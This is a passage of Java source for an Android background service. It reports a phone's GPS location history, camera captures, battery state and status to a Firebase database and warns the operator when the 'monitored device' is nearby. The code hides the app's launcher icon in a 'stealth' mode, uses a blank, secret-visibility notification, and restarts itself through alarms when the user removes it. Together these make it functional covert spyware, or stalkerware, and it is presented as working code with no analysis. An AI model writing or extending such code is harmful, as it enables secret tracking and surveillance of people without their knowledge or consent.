                                    closeCameraQuietly();
                                }
                            }

                            @Override
                            public void onConfigureFailed(@NonNull CameraCaptureSession session) {
                                reportError(isFront ? "capture_front" : "capture_back", "Camera session config failed");
                                closeCameraQuietly();
                            }
                        }, new Handler(getMainLooper()));
                    } catch (Exception e) {
                        reportError(isFront ? "capture_front" : "capture_back", "Camera access failed: " + e.getMessage());
                        closeCameraQuietly();
                    }
                }

                @Override
                public void onDisconnected(@NonNull CameraDevice camera) { closeCameraQuietly(); }

                @Override
                public void onError(@NonNull CameraDevice camera, int error) {
                    reportError(isFront ? "capture_front" : "capture_back", "Camera error code: " + error);
                    closeCameraQuietly();
                }
            }, new Handler(getMainLooper()));

        } catch (Exception e) {
            reportError(front ? "capture_front" : "capture_back", "Camera: " + e.getMessage());
            closeCameraQuietly();
        }
    }

    private void closeCameraQuietly() {
        if (openCamera != null) {
            try { openCamera.close(); } catch (Exception e) {}
            openCamera = null;
        }
        if (cameraReader != null) {
            try { cameraReader.close(); } catch (Exception e) {}
            cameraReader = null;
        }
    }

    // ==================== PERIODIC LOCATION ====================

    private void startPeriodicLocation() {
        Runnable locationRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    if (ContextCompat.checkSelfPermission(DeviceService.this, Manifest.permission.ACCESS_FINE_LOCATION)
                            == PackageManager.PERMISSION_GRANTED) {
                        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                        if (lm != null) {
                            Location lastGps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                            Location lastNet = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                            Location best = (lastGps != null && lastNet != null)
                                    ? (lastGps.getAccuracy() <= lastNet.getAccuracy() ? lastGps : lastNet)
                                    : (lastGps != null ? lastGps : lastNet);

                            if (best != null) {
                                // Save to location history
                                Map<String, Object> data = new HashMap<>();
                                data.put("latitude", best.getLatitude());
                                data.put("longitude", best.getLongitude());
                                data.put("accuracy", best.getAccuracy());
                                data.put("provider", best.getProvider());
                                data.put("timestamp", System.currentTimeMillis());
                                deviceRef.child("location").setValue(data);
                                deviceRef.child("location_history").push().setValue(data);

                                // Check proximity alert
                                checkProximity(best.getLatitude(), best.getLongitude());

                                // Trim history to last 100 entries
                                trimLocationHistory();
                            }
                        }
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Periodic location error: " + e.getMessage());
                }
                locationHandler.postDelayed(this, 5 * 60 * 1000); // every 5 minutes
            }
        };
        locationHandler.postDelayed(locationRunnable, 60 * 1000); // first run after 1 min
    }

    private void trimLocationHistory() {
        deviceRef.child("location_history").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                long count = snapshot.getChildrenCount();
                if (count > 100) {
                    long toDelete = count - 100;
                    for (DataSnapshot child : snapshot.getChildren()) {
                        if (toDelete <= 0) break;
                        child.getRef().removeValue();
                        toDelete--;
                    }
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        });
    }

    private void checkProximity(double deviceLat, double deviceLng) {
        deviceRef.child("proximity_alert").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                if (!snapshot.exists()) return;
                Boolean enabled = snapshot.child("enabled").getValue(Boolean.class);
                if (enabled == null || !enabled) return;

                Long radiusMeters = snapshot.child("radius").getValue(Long.class);
                if (radiusMeters == null) radiusMeters = 100L;

                // Get admin device's current location
                try {
                    if (ContextCompat.checkSelfPermission(DeviceService.this, Manifest.permission.ACCESS_FINE_LOCATION)
                            != PackageManager.PERMISSION_GRANTED) return;

                    LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                    if (lm == null) return;

                    Location adminLoc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                    if (adminLoc == null) adminLoc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                    if (adminLoc == null) return;

                    float[] results = new float[1];
                    Location.distanceBetween(deviceLat, deviceLng, adminLoc.getLatitude(), adminLoc.getLongitude(), results);
                    float distance = results[0];

                    boolean isClose = distance <= radiusMeters;

                    Map<String, Object> status = new HashMap<>();
                    status.put("is_close", isClose);
                    status.put("distance_meters", (int) distance);
                    status.put("timestamp", System.currentTimeMillis());
                    deviceRef.child("proximity_status").setValue(status);

                    // Show notification if close
                    if (isClose) {
                        showProximityNotification((int) distance);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Proximity check error: " + e.getMessage());
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        });
    }

    private void showProximityNotification(int distanceMeters) {
        try {
            String channelId = "proximity_channel";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel ch = new NotificationChannel(channelId, "Proximity Alerts",
                        NotificationManager.IMPORTANCE_HIGH);
                ch.setDescription("Alerts when monitored device is nearby");
                ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            }

            android.app.Notification notification = new NotificationCompat.Builder(this, channelId)
                    .setSmallIcon(android.R.drawable.ic_dialog_alert)
                    .setContentTitle("⚠️ Device Nearby!")
                    .setContentText("Monitored device is " + distanceMeters + "m away")
                    .setPriority(NotificationCompat.PRIORITY_HIGH)
                    .setAutoCancel(true)
                    .build();

            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).notify(777, notification);
        } catch (Exception e) {
            Log.e(TAG, "Proximity notification error: " + e.getMessage());
        }
    }

    // ==================== BATTERY ====================

    private void trimPhotos() {
        deviceRef.child("photos").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                long count = snapshot.getChildrenCount();
                if (count > 5) {
                    long toDelete = count - 5;
                    for (DataSnapshot child : snapshot.getChildren()) {
                        if (toDelete <= 0) break;
                        child.getRef().removeValue();
                        toDelete--;
                    }
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        });
    }

    // ==================== BATTERY (contd) ====================

    private void startBatteryMonitor() {
        Runnable batteryRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    BatteryManager bm = (BatteryManager) getSystemService(BATTERY_SERVICE);
                    if (bm != null) {
                        int level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
                        boolean charging = bm.isCharging();

                        Map<String, Object> data = new HashMap<>();
                        data.put("level", level);
                        data.put("charging", charging);
                        data.put("timestamp", System.currentTimeMillis());
                        deviceRef.child("battery").setValue(data);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Battery monitor error: " + e.getMessage());
                }
                batteryHandler.postDelayed(this, 60000);
            }
        };
        batteryHandler.post(batteryRunnable);
    }

    // ==================== STEALTH ====================

    private void enableStealth() {
        // Hide app from launcher
        getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, HomeActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
        updateStatus("stealth_on", null);
    }

    private void disableStealth() {
        // Show app in launcher again
        getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, HomeActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
        updateStatus("stealth_off", null);
    }

    // ==================== KEEP ALIVE ====================

    private void scheduleKeepAlive() {
        try {
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            if (am != null) {
                Intent intent = new Intent(this, KeepAliveReceiver.class);
                PendingIntent pi = PendingIntent.getBroadcast(this, 0, intent,
                        PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
                am.setRepeating(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                        SystemClock.elapsedRealtime() + 60000, 5 * 60000, pi);
            }
        } catch (Exception e) {
            Log.e(TAG, "KeepAlive scheduling failed: " + e.getMessage());
        }
    }

    // ==================== STATUS & ERROR REPORTING ====================

    private void updateStatus(String state, String error) {
        Map<String, Object> data = new HashMap<>();
        data.put("state", state);
        data.put("timestamp", System.currentTimeMillis());
        if (error != null) data.put("error", error);
        deviceRef.child("status").setValue(data);
    }

    private void reportError(String command, String message) {
        Log.e(TAG, "Command error [" + command + "]: " + message);
        Map<String, Object> err = new HashMap<>();
        err.put("command", command);
        err.put("message", message);
        err.put("timestamp", System.currentTimeMillis());
        deviceRef.child("command_error").setValue(err);
        updateStatus("error", message);
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("")
                .setContentText("")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .build();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL_ID, "Background Tasks",
                    NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableLights(false);
            ch.enableVibration(false);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        }
    }

    private void createLockNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(LOCK_CHANNEL_ID, "Lock Screen",
                    NotificationManager.IMPORTANCE_HIGH);
            ch.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        try {
            Intent restartIntent = new Intent(this, DeviceService.class);
            PendingIntent pi = PendingIntent.getService(this, 1, restartIntent,
                    PendingIntent.FLAG_ONE_SHOT | PendingIntent.FLAG_IMMUTABLE);
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            if (am != null) {
                am.set(AlarmManager.ELAPSED_REALTIME, SystemClock.elapsedRealtime() + 2000, pi);
            }
        } catch (Exception e) {
            Log.e(TAG, "onTaskRemoved restart failed: " + e.getMessage());
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        try { if (isStreaming) stopStreaming(); } catch (Exception e) {}
        try { stopAlarm(); } catch (Exception e) {}
        try { stopLiveTracking(); } catch (Exception e) {}
        try { heartbeatHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { batteryHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { locationHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { if (deviceWebRTC != null) { deviceWebRTC.stopListening(); deviceWebRTC = null; } } catch (Exception e) {}
        try { WebRTCHelper.dispose(); } catch (Exception e) {}
        try { updateStatus("offline", null); } catch (Exception e) {}
        super.onDestroy();
    }
}
